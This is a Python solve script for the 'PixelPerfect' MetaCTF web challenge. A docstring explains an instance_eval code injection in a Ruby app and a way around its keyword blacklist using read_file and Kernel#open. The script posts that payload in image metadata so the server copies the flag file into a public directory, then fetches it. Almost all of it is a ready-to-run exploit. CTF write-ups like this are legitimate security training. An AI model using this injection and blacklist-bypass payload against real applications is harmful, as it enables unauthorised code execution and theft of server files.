#!/usr/bin/env python3
r"""PixelPerfect (MetaCTF SkillBit Web) — instance_eval code injection.

Vulnerability
-------------
`app.rb` builds each "transformation directive" by string interpolation:

    instance_eval("apply_#{directive}('#{value}')")

`directive` (the metadata key before the first `:`) is inserted *unescaped*, so a
key containing `'` breaks out of the intended method call. A blacklist tries to
stop this:

    /system|exec|`|\$|eval|load|require|IO|File|#\{/

But the class defines `read_file(path)` (wraps `File.read`) and `Kernel#open`
is still available, so we can read `/app/flag.txt` and copy it into the
statically-served `public/processed/` directory without touching any blocked
token.

Payload (single metadata line):

    format('x'); open('public/processed/flag.txt','w'){|f|f.write(read_file('flag.txt'))}; read_file: x

- `apply_format('x')`      -> valid method, "x" not in whitelist, no exception
- `open(...){|f|f.write(read_file('flag.txt'))}` -> writes flag to public/processed/flag.txt
- `read_file('x')`         -> ENOENT, rescued by app's per-directive rescue

Then GET /processed/flag.txt.
"""
import argparse
import io
import re
import time

import requests

# 1x1 red PNG
TINY_PNG = (
    b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01"
    b"\x08\x02\x00\x00\x00\x90wS\xde\x00\x00\x00\x0cIDATx\x9cc\xf8\xcf\xc0"
    b"\xf0\x1f\x00\x00\x03\x00\x01\x1d\xf1\xce\xa6\x00\x00\x00\x00IEND\xaeB`\x82"
)

PAYLOAD = (
    "format('x'); open('public/processed/flag.txt','w')"
    "{|f|f.write(read_file('flag.txt'))}; read_file: x"
)


def main():
    p = argparse.ArgumentParser(description="Solve MetaCTF PixelPerfect")
    p.add_argument("--target", default="http://localhost:8080",
                   help="Challenge base URL")
    args = p.parse_args()
    base = args.target.rstrip("/")

    s = requests.Session()
    files = {"image": ("p.png", io.BytesIO(TINY_PNG), "image/png")}
    data = {"metadata": PAYLOAD}

    print(f"[*] POST /process with payload:\n    {PAYLOAD}")
    r = s.post(f"{base}/process", files=files, data=data,
               timeout=60, allow_redirects=False)
    print(f"[*] /process -> {r.status_code}")

    for attempt in range(5):
        r = s.get(f"{base}/processed/flag.txt", timeout=15)
        if r.status_code == 200 and r.text.strip():
            body = r.text
            print(f"[+] GET /processed/flag.txt -> 200, {len(body)} bytes")
            m = re.search(r"SkillBit\{[^}]+\}|MetaCTF\{[^}]+\}|flag\{[^}]+\}", body)
            if m:
                print(f"[+] FLAG: {m.group(0)}")
            else:
                print(f"[+] raw content: {body!r}")
            return 0
        time.sleep(0.5)

    print("[-] flag file not served; checking /processed/ dir listing fallback")
    r = s.get(f"{base}/", timeout=15)
    print(f"[-] last status {r.status_code}")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
